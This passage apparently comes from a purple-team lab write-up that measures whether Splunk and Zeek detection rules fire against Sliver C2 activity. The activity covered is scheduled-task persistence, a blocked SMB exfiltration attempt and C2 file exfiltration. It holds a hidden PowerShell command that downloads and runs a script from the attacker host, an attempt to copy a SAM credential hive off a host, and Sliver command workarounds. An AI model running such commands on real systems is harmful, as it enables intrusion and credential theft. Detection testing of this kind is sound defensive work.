| table _time host Account_Name Task_Name task_command task_args task_runas runas_system
```

| `_time` | Task_Name | task_command | task_args | task_runas | runas_system |
| ------- | --------- | ------------ | --------- | ---------- | ------------ |
| 00:16:42.323 | `\Updater` | `powershell.exe` | `-WindowStyle Hidden -c "IEX((New-Object Net.WebClient).DownloadString('http://192.168.182.133/update.ps1'))"` | `S-1-5-18` | `1` |

Both of `#9`'s trigger conditions - `runas_system=1` and the `DownloadString` match in `task_args` -
are satisfied by the same row. This is the matrix's standard for "fires": the shipped search text
run verbatim over the window that contains the attack, not a reading of alert history.

A second, accidental confirmation: a fresh THEPUNISHER session, `e65c8037`, appeared on its own well
after this phase, noticed only while selecting a session in the Sliver picker during phase 12. No
command asked for it. The likeliest explanation is `\Updater` completing a trigger cycle and
relaunching the implant - which, if true, is persistence actually working, observed as a side
effect rather than deliberately tested. It was left alone; neither of its two uses this run needed
it.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#9` Scheduled Task Persistence (THEPUNISHER) | fires, 1 of 1, `\WindowsDefenderScan` | fires, 1 of 1, `\Updater`; registration survived an unrelated C2 outage; a later unexplained-but-consistent session suggests the task also ran | M - ✓ fires |

### Phase 11 - SMB Exfil Attempt, step 9

**Three attempts to send the command, one real result.** `Copy-Item 'C:\Windows\Temp\sam_tp.hive'
'\\SPIDERMAN\BenignShare\sam_tp.hive'` from THEPUNISHER (`4d194f76`, post-reconnect), aimed at the
same local host firewall rule step 7 and [the 15 December
measurement](coverage-matrix-3-step-7.md#phase-11---smb-exfil-attempt-blocked-by-a-local-host-firewall-rule---measured-4-dec-2026-mechanism-measured-15-dec-2026)
already found on SPIDERMAN.

1. `cmd.exe /c "copy ... \\SPIDERMAN\BenignShare\..."` with two backslashes typed before
   `SPIDERMAN`: Sliver's `execute -o` halves a doubled backslash inside a quoted string, so one
   landed on the target. Result: "The system cannot find the path specified" - a local-path error,
   not the expected network error, because the path itself was malformed before it ever reached the
   network stack. This is the same artifact step 7's Phase 11 section already documents; doubling to
   four backslashes is the fix there too.
2. The same command with four backslashes produced heavy console garbling on the operator's side
   (`Ctrl+U` did not fully clear it), with no clean read of the result. Abandoned rather than
   fought.
3. Switched to PowerShell's `Copy-Item` through `-EncodedCommand` (UTF-16LE base64, no backslashes
   or quotes in the argument at all, so none of Sliver's quoting behavior can touch it). First try,
   `execute -o powershell.exe -EncodedCommand <base64>`, failed before it ever reached the target:
   Sliver's own flag parser matched part of `-EncodedCommand` against one of its own short flags and
   returned `[*] Stderr saved at ncodedCommand`, exit status 1. Inserting `--` immediately after
   `powershell.exe` to mark "end of Sliver's own flags" fixed it:
   `execute -o powershell.exe -- -EncodedCommand <base64>`. This is a different failure mode from
   the backslash-halving above - not a quoting artifact inside an argument, but Sliver's parser
   consuming part of an argument it should have passed through untouched - and it is new to this
   matrix; nothing in the existing Phase 11 section names it.

The third attempt returned the genuine result:

```
Copy-Item : The network path was not found
```

**Zeek, and the same packet signature already on record.**

```splunk
index=* sourcetype=zeek source="*conn.log" dest_ip=192.168.182.138 dest_port=445 earliest=-10m
| table _time _raw
```

| `_time` | `orig_p` | `duration` | `orig_pkts` | `orig_ip_bytes` | `resp_pkts` | `conn_state` |
| ------- | -------- | ---------- | ----------- | --------------- | ----------- | ------------ |
| 00:29:53.863 | 50933 | 3.003991 | 3 | 156 | 0 | S0 |
| 00:30:00.880 | 50933 | - | 1 | 52 | 0 | S0 |
| 00:30:08.898 | 50933 | - | 1 | 52 | 0 | S0 |

One source port across all three rows - one connection attempt, not three. The gaps between SYNs
(within the first row and across the three) are 1, 2, 4, 8 seconds, and the packet split is
`3 + 1 + 1 = 5` - the exact shape [already established in the 15 December
measurement](coverage-matrix-3-step-7.md#two-instruments-measured-15-december-agreeing-packet-for-packet): one attempt,
five retransmitted SYNs, Zeek's attempt-timeout splitting the sequence into three flow rows.
`resp_pkts = 0` on every row, same as before: nothing came back at all, not merely no SYN-ACK.

This run checked only Zeek - SPIDERMAN's `pfirewall.log` was not cross-referenced this time, so
this is a reproduction of Zeek's own signature, not a repeat of the two-instrument agreement. And
this run is IPv4-only by design (`ms_tcpip6` disabled estate-wide), so there is no IPv6 family to
test in parallel the way step 7 had; the absence of an IPv6 row here is the run's own scope, not a
finding.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| Local host firewall rule (`Block-THEPUNISHER-SMB`, inbound on SPIDERMAN) | blocks; "network path not found"; one attempt, five SYNs, `resp_pkts 0` | same block, same packet-level signature (3+1+1 packets, gaps 1/2/4/8, `resp_pkts 0`); IPv4 only, by this run's own scope; two new `execute -o` quoting artifacts surfaced and fixed along the way | M |
| `#15` Large Outbound Transfer | silent - correct | silent - correct; SMB blocked before data leaves THEPUNISHER | M |

### Phase 12 - C2 Exfil via Sliver MTLS Download, step 9

**First attempt, and a false negative caused by the test file, not by any control.** On THEPUNISHER
(`4d194f76`), `C:\Temp\exfil.bin` was meant to be a 15,000,000-byte stand-in for exfiltrated data,
built with `fsutil file createnew`. The first try, typed as a bare unquoted argument after
`execute -o powershell.exe --`, lost every backslash in the path (not merely a doubled pair -
`C:\Temp\exfil.bin` arrived as `C:Tempexfil.bin`, which PowerShell resolved as a drive-relative path
and created the file inside `frankcastle`'s home folder instead). Corrected with a single
`-EncodedCommand` that cleaned up the misplaced file and created the correct one in one shot - no
backslash survives base64 encoding, so this class of mangling cannot reach it. Result: `File
C:\Temp\exfil.bin is created`, in the right place this time.

`download "C:\Temp\exfil.bin"` (quoted - the native `download` command has the same unquoted-argument
problem as `execute -o`, a separate instance of it rather than the same bug reappearing) returned
`Wrote 15000000 bytes (1 file successfully, 0 files unsuccessfully) to /home/kali/exfil.bin`.

Measuring `#15` needs a completed connection, because [Zeek writes the final `conn.log` entry only
at connection teardown](coverage-matrix-3-step-7.md#phase-12---c2-exfil-via-sliver-mtls-download---measured-4-dec-2026), a fact
step 7's own Phase 12 section already states. This run adds a mechanical detail to it: Sliver's
`kill` command removed the session from `sessions` (confirmed: THEPUNISHER no longer listed), but
did **not** close the underlying socket - `ss -tn | grep 182.137` on Kali still showed `ESTAB` on
port `50905` afterward. Closing it took a direct, surgical kill from the Kali side:
`sudo ss -K dst 192.168.182.137 dport 50905`, which worked and immediately produced a finished row.

```
orig_h=192.168.182.137  orig_p=50905  resp_p=443  duration=1512.670318s
orig_bytes=33953  resp_bytes=11615  conn_state=RSTR  missed_bytes=0
orig_pkts=445  orig_ip_bytes=51884
```

33,953 bytes for a connection that was supposed to carry a 15 MB file. `missed_bytes=0` rules out a
Zeek capture gap, and `orig_pkts=445` / `orig_ip_bytes=51884` rule out a bookkeeping error: the wire
genuinely carried about 50 KB, not 15 MB that Zeek mistallied. `fsutil file createnew` allocates a
sparse, all-zero file - it does not write real content - and Sliver, like most C2 frameworks,
compresses data in transit. An all-zero 15 MB payload compresses to a few tens of kilobytes, which
is exactly what crossed the wire. Sliver's client-side "Wrote 15000000 bytes" message reports the
size on disk at Kali **after decompression**, so it is consistent with this explanation, not
evidence against it. **This is a test-methodology finding, not a control or a tooling gap**: the
emptiness of the test file defeated a volume-based rule regardless of any host or network control,
and it would defeat it against an unhardened estate exactly the same way.

**Second attempt, with real entropy, on SPIDERMAN (`bfadcb59`) because THEPUNISHER's implant was
already spent proving the first point.** Built with a single `-EncodedCommand`:

```powershell
$b=New-Object byte[](15000000); (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes('C:\Temp\exfil2.bin',$b)
```

`WriteAllBytes` returns nothing, so success was confirmed separately before downloading -
`(Get-Item 'C:\Temp\exfil2.bin').Length` returned `15000000` - a check the first attempt skipped,
which is part of why its false negative was not caught sooner. `download "C:\Temp\exfil2.bin"`
returned `Wrote 15000000 bytes (1 file successfully, 0 files unsuccessfully) to
/home/kali/exfil2.bin`. `kill` on `bfadcb59` removed the session from `sessions` as before, but this
time `ss -tn | grep 182.138` was already empty before any forced close was attempted - unlike
THEPUNISHER's socket, this one had already torn down cleanly on its own. The two trials disagree on
how promptly `kill` closes the underlying socket; this is recorded as observed, not explained.

```
orig_h=192.168.182.138  orig_p=50966  resp_p=443  duration=1992.000540s
orig_bytes=15037551  resp_bytes=11432  conn_state=SF  missed_bytes=0
orig_pkts=11408  orig_ip_bytes=15497139
```

15,037,551 bytes against a 15,000,000-byte file - 0.25% overhead across the whole half-hour session,
essentially a 1:1 match. Genuine entropy does not compress away.

```spl
index=* sourcetype=zeek source="*conn.log" src_ip=192.168.182.138 dest_ip=192.168.182.133 dest_port=443 earliest="12/26/2026:00:00:00" latest=now
| rex field=_raw "^(?P<ts>\S+)\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t(?P<orig_bytes>\S+)"
| bucket _time span=10m
| stats sum(orig_bytes) as bytes_out by _time
| eval mb_out=round(bytes_out/1024/1024,2)
```

| `_time` | `mb_out` |
| ------- | -------- |
| 00:00 | 0.03 |
| 00:10 | **14.35** |

Zeek's `_time` for a `conn.log` row is the connection's **start**, not its end, so the whole 15 MB
lands in the one bucket that contains `00:17:52` - the session's start time - regardless of how long
the connection stayed open afterward. 14.35 MB clears the 10 MB placeholder threshold with a 4.35 MB
margin. `#15` fires.

**What this does and does not reproduce from step 7.** Step 7 measured THEPUNISHER sustaining 25 of
25 ten-minute buckets above threshold over hours of an undisturbed beacon. Step 9's confirmed
measurement is one bucket, on SPIDERMAN, taken by deliberately forcing a connection closed early
enough to get a reading at all - the methodology that makes a measurement possible this run also
caps the window it measures. That the rule fires on real high-volume C2 traffic post-hardening is
confirmed; that it would sustain the same 25-of-25 pattern here was not separately tested, and the
host it fired on is not the host step 7's version fired on. `#15`'s own logic is host-agnostic, so
the substitution is treated as valid for the question step 9 is asking.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#15` Large Outbound Transfer | fires continuously, 25 of 25 buckets, THEPUNISHER | fires, one bucket at 14.35 MB, SPIDERMAN; first attempt (THEPUNISHER, all-zero test file) was a false negative from test methodology, caught and corrected before drawing a conclusion | M - ✓ fires |

> **Added 28 December 2026.** The search above is narrowed to SPIDERMAN and the C2 address. The shipped `#15`, run over the
> same night, returns one row more: THEPUNISHER at 00:00, 12.5 MB to `20.209.11.97`. That is
> [Defender uploading this run's implant](coverage-matrix-5-after-the-runs.md#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft), and not the exfiltration.

### Limits of this run

- **Wazuh and Suricata were not independently re-checked.** Step 7 had a full four-layer breakdown
  for phases 8-12; step 9 measured Splunk/Sysmon/WinEventLog and Zeek only. Whether the Wazuh rules
  that fired on step 7's SPIDERMAN escalation chain would fire here too is unmeasured, and moot for
  the escalation chain specifically since step 9 did not run it (see the scope note above). Two rules
  were read [on 26 December](coverage-matrix-5-after-the-runs.md#wazuh-in-step-9-two-rules).
- **Phase 10's exact `Register-ScheduledTask` command text is not reproduced here.** Step 7's
  version shows the literal PowerShell; step 9's equivalent command was sent during the `Ctrl+Z`
  incident and was never cleanly echoed back before the console broke. What is measured - the
  resulting `4698` event and its `rex`-extracted fields - stands on its own regardless.
- **Phase 9b's hashes were not re-extracted or re-cracked.** Step 7 already did this; re-running it
  would answer a question step 9 was not asking.
- **The `#15` measurement is one bucket, not a sustained run**, for the reason given above.
- **The new THEPUNISHER session `e65c8037`** is noted and was not investigated further - it was not
  needed for anything this run still had to measure, and chasing it would have meant running a sixth,
  unplanned phase.

### Step 9 verdict - parity with step 7

Every phase that step 9 was scoped to measure - 8, 9b, 10, 11, 12 - reproduced the same result
step 7 recorded for it, once the one test-methodology error in phase 12's first attempt was caught
and corrected. Two new
Sliver `execute -o` / `download` quoting artifacts surfaced along the way (unquoted bareword
arguments losing every backslash rather than halving a doubled pair; `-EncodedCommand` being
partially consumed by Sliver's own flag parser without a `--` separator) and are recorded here for
the first time, alongside the already-known doubled-backslash artifact reproducing exactly as
before. No control regressed and no control newly failed between step 7 and step 9; the estate's
hardening holds under steady, IPv4-only internet the same way it held without it.
